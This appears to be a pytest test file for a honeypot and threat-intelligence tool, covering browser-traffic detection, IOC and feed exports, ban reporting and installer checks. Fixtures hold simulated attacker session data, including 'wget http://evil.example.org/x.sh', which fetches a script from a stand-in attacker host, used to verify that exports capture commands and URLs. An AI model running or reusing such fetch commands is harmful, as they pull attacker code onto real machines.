"""Who gets which block, what the exports keep, and what the installer writes."""
import asyncio
import os
import re
import subprocess
from pathlib import Path

import pytest

import collector
import db_init
import honeypot
import ioc
import feed
import proxy_monitor

ROOT = Path(__file__).resolve().parent.parent
COOKIE = b"\x21\x12\xa4\x42"


def _ice_tcp(body=b""):
    """A WebRTC ICE-TCP connectivity check: RFC 4571 length, then a STUN binding request."""
    msg = b"\x00\x01" + len(body).to_bytes(2, "big") + COOKIE + b"t" * 12 + body
    return len(msg).to_bytes(2, "big") + msg


def test_an_ice_tcp_check_is_browser_like():
    assert honeypot._from_browser(_ice_tcp())
    assert honeypot._from_browser(_ice_tcp(b"abcd") + _ice_tcp())


@pytest.mark.parametrize("data", [
    b"SSH-1" + b"x" + COOKIE + b"payload",          # the cookie at the same place is not enough
    _ice_tcp()[:2] + b"\x01\x01" + _ice_tcp()[4:],  # not a request
    b"\x00\x99" + _ice_tcp()[2:],                   # the framing does not fit the message
], ids=["cookie-only", "response", "bad-length"])
def test_the_cookie_alone_does_not_shorten_a_block(data):
    assert not honeypot._from_browser(data)


def test_a_proxy_event_is_browser_like(monkeypatch):
    seen = []
    monkeypatch.setattr(proxy_monitor, "_on_attack", seen.append)
    monkeypatch.setattr(proxy_monitor.geoip, "lookup", lambda ip: (50.0, 14.0, "X", "Y"))
    monkeypatch.setattr(proxy_monitor, "_seen", {})
    proxy_monitor._process_lines(['8.8.4.4 [01/Dec/2026:10:00:00 +0000] "bait.example.org" -> 127.0.0.1:1 517/0 0.0s'])
    assert [e["browser_like"] for e in seen] == [True]


def _row(protocol, payload="", ip="8.8.4.4"):
    return {"src_ip": ip, "protocol": protocol, "payload": payload, "ts": "2026-12-01T10:00:00",
            "country": "X", "isp": "Y", "dst_port": 1}


def test_proxy_events_alone_are_not_exported():
    rows = [_row("https", "bait.example.org") for _ in range(5)]
    assert ioc.build(rows, lambda ip: True, lambda ip: False)["ips"] == []
    assert feed.build(rows, lambda ip: True, lambda ip: False) == []
    rows.append(_row("ssh", "[login=a:b] "))
    assert ioc.build(rows, lambda ip: True, lambda ip: False)["ips"][0]["hits"] == 6
    assert feed.build(rows, lambda ip: True, lambda ip: False)[0]["hits"] == 6


def _stored(tmp_path, monkeypatch, creds):
    import sqlite3
    db = str(tmp_path / "a.db")
    monkeypatch.setattr(db_init, "DB_PATH", db)
    monkeypatch.setattr(honeypot, "DB_PATH", db)
    db_init.init()
    honeypot._persist({"ts": "t", "src_ip": "8.8.4.4", "dst_port": 22, "protocol": "ssh", "payload": "",
                       "creds": creds, "country": "X", "lat": 0, "lon": 0, "isp": "Y"})
    return sqlite3.connect(db).execute("SELECT payload FROM attacks").fetchone()[0]


@pytest.mark.parametrize("first", ["[ -d /tmp ] && cd /tmp", "echo [x]", "echo ] "])
def test_a_bracket_in_a_command_does_not_cut_the_export(tmp_path, monkeypatch, first):
    creds = "login=a:b | cmd=%s | cmd=wget http://evil.example.org/x.sh | ja3=%s" % (first, "0" * 32)
    d = ioc.build([_row("ssh", _stored(tmp_path, monkeypatch, creds))], lambda ip: True, lambda ip: False)
    assert [c["command"] for c in d["commands"]] == [first.strip(), "wget http://evil.example.org/x.sh"]
    assert d["urls"] == ["http://evil.example.org/x.sh"] and d["ja3"]


def test_a_long_session_keeps_its_commands(tmp_path, monkeypatch):
    creds = "login=a:b | cmd=wget http://evil.example.org/x.sh" + " | cmd=" + ("y" * 300 + " | cmd=") * 20 + "z"
    payload = _stored(tmp_path, monkeypatch, creds)
    assert len(payload) <= honeypot.MAX_SESSION
    d = ioc.build([_row("ssh", payload)], lambda ip: True, lambda ip: False)
    assert d["urls"] == ["http://evil.example.org/x.sh"]


@pytest.mark.parametrize("country", ["Unknown", "NoDB", "X"])
def test_a_ban_is_reported_once(tmp_path, monkeypatch, country):
    db = str(tmp_path / "a.db")
    monkeypatch.setattr(db_init, "DB_PATH", db)
    monkeypatch.setattr(collector, "DB_PATH", db)
    db_init.init()
    monkeypatch.setattr(collector.geoip, "lookup", lambda ip: (0.0, 0.0, country, "Unknown"))
    monkeypatch.setattr(collector.subprocess, "check_output", lambda *a, **k: "`- Banned IP list:\t8.8.4.4\n")
    assert [len(collector.poll_host("h")) for _ in range(3)] == [1, 0, 0]


def _setup_sh():
    return (ROOT / "setup.sh").read_text()


def test_the_written_config_is_the_one_that_is_read(tmp_path):
    text = _setup_sh()
    template = text[text.index("<< CONF\n") + 8:text.index("\nCONF\n")]
    values = {"SNIPROXY_SERVER": "proxy.example.org", "SNIPROXY_SSH_USER": "logs", "HOME_IP": "203.0.113.9",
              "SERVER_PORT": "5056", "MIKROTIK_AUTO_BLOCK": "false", "MIKROTIK_AB_THRESHOLD": "3",
              "SCANNER_ENABLED": "false", "THREAT_INTEL_ENABLED": "false", "THREAT_INTEL_AUTOBLOCK": "false",
              "DB_RETENTION": "90", "HOME_LAT": "0", "HOME_LON": "0", "AUTH_RATE_LIMIT": "0",
              "ALERTS_SMTP_PORT": "587", "ALERTS_SYSLOG_PORT": "514", "MQTT_PORT": "1883",
              "HONEYPOT_SSH_PORT": "2222", "HONEYPOT_HTTP_PORT": "8080", "SERVER_HOST": "0.0.0.0",
              "ALERTS_ENABLED": "false", "FSC_ENABLED": "false"}
    conf = tmp_path / "a.conf"
    conf.write_text(re.sub(r"\$\{(\w+)\}", lambda m: values.get(m[1], ""), template))
    out = subprocess.run([os.sys.executable, "-c", "import conf; print(conf.PROXY_SERVER, conf.PROXY_SSH_USER, conf.HOME_IP)"],
                         env={"PATH": "/usr/bin:/bin", "SENTINEL_CONF": str(conf)}, cwd=ROOT,
                         capture_output=True, text=True, check=True).stdout
    assert out.split()[-3:] == ["proxy.example.org", "logs", "203.0.113.9"]


def test_the_service_user_gets_the_ssh_key(tmp_path):
    text = _setup_sh()
    block = text[text.index("# Config readable by the run user"):text.index("# ── write systemd unit")]
    script = ('chown() { echo "chown $*"; }\nRUN_USER=svc RUN_GROUP=svc CONF_DIR=/c CONF_FILE=/c/f APP_DIR=/a '
              'SSH_KEY_PATH=/a/conf/id\n' + block)
    out = subprocess.run(["bash", "-c", script], capture_output=True, text=True, check=True).stdout
    assert "chown -h svc:svc /a/conf/id /a/conf/id.pub" in out


def test_geoip_takes_only_what_it_downloaded(tmp_path):
    """A file somebody else put into /tmp must not end up as the database."""
    text = _setup_sh()
    func = text[text.index("download_geoip() {"):text.index("# ── venv setup")]
    (tmp_path / "planted").mkdir()
    (tmp_path / "planted" / "GeoLite2-City.mmdb").write_text("planted")
    (tmp_path / "planted" / "GeoLite2-ASN.mmdb").write_text("planted")
    script = ('ok() { :; }; info() { :; }; warn() { :; }\n'
              'curl() { while [ "$1" != -o ]; do shift; done; d=$(mktemp -d); mkdir "$d/x"\n'
              '  e=GeoLite2-City; case "$2" in *ASN*) e=GeoLite2-ASN;; esac\n'
              '  echo real > "$d/x/$e.mmdb"; tar -czf "$2" -C "$d" x; rm -rf "$d"; }\n'
              f'APP_DIR={tmp_path}/app\n' + func + "download_geoip key\n")
    subprocess.run(["bash", "-c", script], check=True, capture_output=True)
    for name in ("City", "ASN"):
        assert (tmp_path / "app" / "data" / f"GeoLite2-{name}.mmdb").read_text() == "real\n"
